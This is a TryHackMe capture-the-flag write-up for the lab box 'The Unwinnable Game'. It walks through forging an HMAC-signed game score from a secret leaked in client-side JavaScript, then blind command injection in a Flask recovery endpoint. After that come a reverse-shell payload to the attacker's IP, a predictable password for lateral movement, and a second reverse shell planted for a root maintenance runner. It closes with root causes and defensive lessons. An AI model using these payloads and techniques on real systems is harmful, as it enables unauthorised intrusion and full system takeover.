# TryHackMe — SQ1: The Unwinnable Game

**Target:** `10.114.159.139`
**Date:** 2026-12-05
**Attacker:** `192.168.157.141` (nightbird@parrot)

## Summary

A Flask web app hosts a whack-a-mole style minigame that "ransoms" a town's files. The client-side JavaScript leaks an HMAC secret used to sign score submissions, allowing a forged high score to unlock a session cookie and a `/vault` panel. The vault's "file recovery" feature is vulnerable to OS command injection, giving a foothold as user `relay`. Local enumeration reveals a deterministic password-generation script for a second user, `operator`, and a root-owned maintenance runner that executes any script dropped into `operator`'s maintenance directory as root — a straightforward path to full root compromise.

**Flags captured:**

| Stage | Flag |
|---|---|
| Vault (initial bypass) | `THM{never_trust_a_client_side_scoreboard}` |
| User (`relay`) | `THM{the_stream_gives_up_its_files}` |
| Enumeration (`/opt/cypher-stream`) | `THM{the_key_was_hiding_in_the_comments}` |
| Operator | `THM{same_recipe_every_time}` |
| Root | `THM{the_yeti_trusted_too_soon}` |

---

## 1. Recon

Full TCP port scan with `nmap`:

```
nmap -p- -v 10.114.159.139
```

```
PORT      STATE SERVICE
22/tcp    open  ssh
31337/tcp open  Elite
```

Service/version detection:

```
nmap -p 22,31337 -A 10.114.159.139
```

```
22/tcp    open  ssh    OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
31337/tcp open  http   Werkzeug httpd 3.1.9 (Python 3.12.3)
|_http-title: Cypher Creek Ransom Portal
```

Two open ports: standard SSH, and a Python/Werkzeug (Flask dev server) web app on the "elite" port 31337, titled **Cypher Creek Ransom Portal**.

---

## 2. Web Enumeration

Browsing to `http://10.114.159.139:31337` shows **The Yeti's Ransom Portal** — a 3×3 whack-a-mole minigame ("Click the Yeti before he vanishes") that gates access to a file-recovery vault.

![The Yeti's Ransom Portal](images/01-yeti-portal.png)

Playing normally tops out at a low score (rounds get faster each time via `windowMs = 1000 * 0.75^(round-1)`), which isn't enough to win.

`feroxbuster` against the site turned up nothing beyond the game itself, so attention moved to the client-side code.

### Intercepting score submission in Burp

Each game ends with a POST to `/api/score`:

```http
POST /api/score HTTP/1.1
Host: 10.114.159.139:31337
Content-Type: application/json

{"score": 10, "sig": "d34fc97b1f1929bdd2542149e67dfbbf0f11080083b90bfb6c15f9ff3754581b"}
```

```json
{"ok": true, "won": false}
```

![Burp: score 10, won false](images/02-burp-score10-lost.png)

The signature is accepted (`"ok": true`), but the score is too low to win — confirming `sig` is a valid, verifiable signature rather than random noise, and that the threshold is purely a score check.

### Source code analysis — `game.js`

Viewing page source revealed the client-side game logic, including the secret used to sign scores:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";

async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
  const data = await res.json();
  if (data.won) {
    window.location.href = "/vault";
  }
}
```

**Key finding:** the signature is `HMAC-SHA256(SCORE_SECRET, String(score))`, computed entirely client-side with a secret that ships in the JavaScript. The server trusts this client-computed signature to validate the score — a classic client-side trust vulnerability. The secret's own name (`yeti-loves-round-numbers`) hints that a round number (e.g. 100, 1000, 10000) is the winning threshold.

---

## 3. Exploitation — Forging a Winning Score

### Generating a valid signature

Using CyberChef's HMAC recipe (key: `yeti-loves-round-numbers`, SHA256) on the input `1000`:

![CyberChef HMAC(1000)](images/04-cyberchef-hmac.png)

```
HMAC-SHA256("1000", key="yeti-loves-round-numbers")
= ab3e51fd9eba1914ebb987efca383ef029b2d80eddebd9a80cedb7f247bddba0
```

### Submitting the forged score

Replaying `/api/score` with the forged signature:

```http
POST /api/score HTTP/1.1
Host: 10.114.159.139:31337
Content-Type: application/json

{"score": 1000, "sig": "ab3e51fd9eba1914ebb987efca383ef029b2d80eddebd9a80cedb7f247bddba0"}
```

```json
{"message": "That's... not supposed to happen.", "ok": true, "won": true}
```

The response also sets a session cookie:

```
Set-Cookie: session=eyJ3b24iOnRydWV9.axQhEA.5IShYU3ype3GNB2_se7GUfS7UoI; HttpOnly; Path=/
```

![Burp: score 1000, won true, Set-Cookie](images/03-burp-score1000-won.png)

> **Tip:** this whole exploit can be done without Burp at all — from the browser's DevTools console on the game page, simply running `submitScore(1000)` calls the real `hmacSha256Hex()` function already loaded by `game.js`, computes the signature client-side, and lets the browser handle the `Set-Cookie` and redirect automatically.

### Using the session cookie in the browser

Since the cookie is `HttpOnly`, it can't be set via `document.cookie` in the console — it has to be added manually through DevTools:

1. Open DevTools (`F12`) on the game page.
2. Go to **Application → Storage → Cookies** and select the site's origin.
3. Expand the collapsed **Cookies** entry if the table isn't visible yet.

![DevTools Application cookies panel](images/05-devtools-cookies-panel.png)

4. Add a new row: `Name: session`, `Value: eyJ3b24iOnRydWV9.axQhEA.5IShYU3ype3GNB2_se7GUfS7UoI`, `Path: /`.
5. Navigate to `http://10.114.159.139:31337/vault`.

This loads the vault panel directly, without needing to replay the win through Burp.

---

## 4. Vault Access — First Flag

With the forged session cookie in place, `GET /vault` returns the unlocked panel and the first flag, plus a new attack surface: a **File recovery** form.

![Vault panel with flag and recovery form](images/06-vault-flag.png)

```
🏆 Impossible. But here you are.
THM{never_trust_a_client_side_scoreboard}

File recovery
Enter a household to recover its files from the Cypher Stream.
[ e.g. creekside_inn ]  [ Recover ]
```

---

## 5. Exploitation — Command Injection in `/api/recover`

Viewing `vault.js` shows the recovery form POSTs to `/api/recover`:

```javascript
document.getElementById("recover-form").addEventListener("submit", async (e) => {
  e.preventDefault();
  const household = document.getElementById("household").value;
  const res = await fetch("/api/recover", {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: "household=" + encodeURIComponent(household),
  });
  const data = await res.json();
});
```

The `household` parameter looked like a strong candidate for OS command injection on the server side. Testing with a `sleep` payload confirmed it: the response was delayed by roughly the sleep duration, proving the parameter reaches a shell.

```http
POST /api/recover HTTP/1.1
Host: 10.114.159.139:31337
Content-Type: application/x-www-form-urlencoded
Cookie: session=eyJ3b24iOnRydWV9.axQhEA.5IShYU3ype3GNB2_se7GUfS7UoI

household=; sleep 2
```

```json
{
  "output": "[recover] searching the Cypher Stream for ''...\n[recover] no bundle for '' in the stream.\n[recover] check the household name and try again.\n"
}
```

![Burp: command injection test with sleep 2](images/07-burp-recover-sleep.png)

The response itself shows no error and the "no bundle" message for an empty household — but the ~2 second delay confirmed the injected `sleep 2` executed server-side, validating blind command injection.

### Getting a reverse shell

With injection confirmed, a reverse shell payload was sent (URL-encoded) in the same parameter:

```http
household=; bash -c 'bash -i >& /dev/tcp/192.168.157.141/4444 0>&1'
```

Catching the connection with a local listener:

```
nc -nlvp 4444
```

```
Listening on 0.0.0.0 4444
Connection received on 10.114.159.139 36672
relay@tryhackme-2404:~/relay-app$
```

![Netcat: reverse shell as relay](images/08-netcat-relay-shell.png)

**Foothold achieved** as `relay` (uid=1001, gid=1001), working directory `/home/relay/relay-app`.

---

## 6. Local Enumeration — User Flag

```
relay@tryhackme-2404:~$ cat user.txt
THM{the_stream_gives_up_its_files}
```

Home directory contents: `relay-app/`, `user.txt`, `venv/`.

### `.bash_history` trail

`relay`'s bash history pointed straight at an interesting directory and a privilege-escalation attempt:

```
cd /opt
cd cypher-stream
python3 keygen.py
cat flag_enum.txt
cat keygen.py
python3 keygen.py
su operator
```

### `/opt/cypher-stream`

```
relay@tryhackme-2404:/opt/cypher-stream$ ls -la
-rwxr-x--- 1 relay relay   40 flag_enum.txt
-rwxr-x--- 1 relay relay  730 keygen.py
drwxr-x--- 2 relay relay 4096 queue/
-rwxr-x--- 1 relay relay  876 recover.sh
-rw-r--r-- 1 root  root  1087 relay-maintenance-runner.py
```

```
$ cat flag_enum.txt
THM{the_key_was_hiding_in_the_comments}
```

Two scripts stood out: `keygen.py` (readable by `relay`) and `relay-maintenance-runner.py` (world-readable, owned by `root`).

---

## 7. Lateral Movement — Cracking the `operator` Password

### `keygen.py`

```python
"""
Internal tool. Regenerates the operator maintenance account's password
whenever the relay is re-imaged, so we never ship the same password twice
across deployments. Derives from the box's own hostname plus our fixed
rotation salt. Deterministic, no state to lose, no secret to leak in
a config file.

Do not commit the salt anywhere public. (B.)
"""
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]
```

The script derives the `operator` account's password deterministically from the box's **hostname** plus a hardcoded salt (`ransommit-cypher-2026`), taking the first 16 hex characters of the SHA-256 digest. Because the salt is embedded in the script and readable by `relay`, and the hostname is trivially known from the shell prompt, the password can simply be regenerated on the box itself.

### Switching to `operator`

```
relay@tryhackme-2404:/opt/cypher-stream$ python3 keygen.py
88986b5ea2e6d9c5

relay@tryhackme-2404:/opt/cypher-stream$ su operator
Password: 88986b5ea2e6d9c5
operator@tryhackme-2404:/opt/cypher-stream$
```

### Operator flag

```
operator@tryhackme-2404:~$ cat operator.txt
THM{same_recipe_every_time}
```

Home directory contents: `README`, `maintenance/`, `operator.txt`.

---

## 8. Privilege Escalation — Root via the Maintenance Runner

### `README`

```
Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)
```

This directly confirms the behavior already seen in `relay-maintenance-runner.py` back in `/opt/cypher-stream`:

```python
TASKS_DIR = "/home/operator/maintenance"
OPERATOR_UID = pwd.getpwnam("operator").pw_uid

def process_once():
    for name in os.listdir(TASKS_DIR):
        path = os.path.join(TASKS_DIR, name)
        st = os.lstat(path)
        if not stat.S_ISREG(st.st_mode):
            continue
        if st.st_uid != OPERATOR_UID:
            continue
        time.sleep(2)
        subprocess.run(["/bin/bash", path], timeout=10)
        os.remove(path)

if __name__ == "__main__":
    while True:
        process_once()
        time.sleep(3)
```

Running as **root** (it's a root-owned script, presumably launched by a root cron job or service), this daemon polls `/home/operator/maintenance` every 3 seconds. Any regular file owned by `operator` dropped there is executed with `/bin/bash` — as root — and then deleted. `operator` has no `sudo` rights, but this runner is effectively unrestricted root code execution as a substitute.

### Dropping a root reverse shell

```
operator@tryhackme-2404:~$ cd maintenance
operator@tryhackme-2404:~/maintenance$ echo "bash -i >& /dev/tcp/192.168.157.141/4445 0>&1" > shell.sh
```

Catching the callback on a second listener:

```
nc -nlvp 4445
```

```
Listening on 0.0.0.0 4445
Connection received on 10.114.159.139 49552
root@tryhackme-2404:/# id
uid=0(root) gid=0(root) groups=0(root)
```

![Netcat: reverse shell as root](images/09-netcat-root-shell.png)

### Root flag

```
root@tryhackme-2404:~# cat root.txt
THM{the_yeti_trusted_too_soon}
```

---

## 9. Root Cause Summary

| Stage | Vulnerability | Root cause |
|---|---|---|
| Vault bypass | Client-side score validation | `SCORE_SECRET` and the HMAC signing routine shipped in client-side JS (`game.js`), letting an attacker forge any score/signature pair that the server would accept as legitimate. |
| Foothold | OS command injection | `/api/recover`'s `household` parameter is passed unsanitized into a shell command on the server. |
| Lateral movement (`relay` → `operator`) | Weak/predictable credential generation | `operator`'s password is deterministically derived from a world-knowable hostname and a hardcoded salt stored in a script readable by a lower-privileged user. |
| Privilege escalation (`operator` → `root`) | Insecure "sudo substitute" automation | A root-owned watcher script executes any file an unprivileged user (`operator`) places in a monitored directory, with no validation of file content — functionally equivalent to unrestricted `sudo bash`. |

**Takeaways:**
- Never trust client-computed values (scores, signatures, prices) for server-side authorization decisions — all integrity checks must be server-side.
- Sanitize or avoid shell interpolation entirely for any user-controlled input reaching `subprocess`/`os.system` calls; prefer parameterized/argument-list execution with strict allow-listing.
- Deterministic "password rotation" based on non-secret inputs (hostname) plus a static salt provides no real security — it's just obfuscation.
- A "maintenance automation" pattern that blindly executes anything dropped by a lower-privileged account, run with root privileges, is privilege escalation by design, regardless of intent.
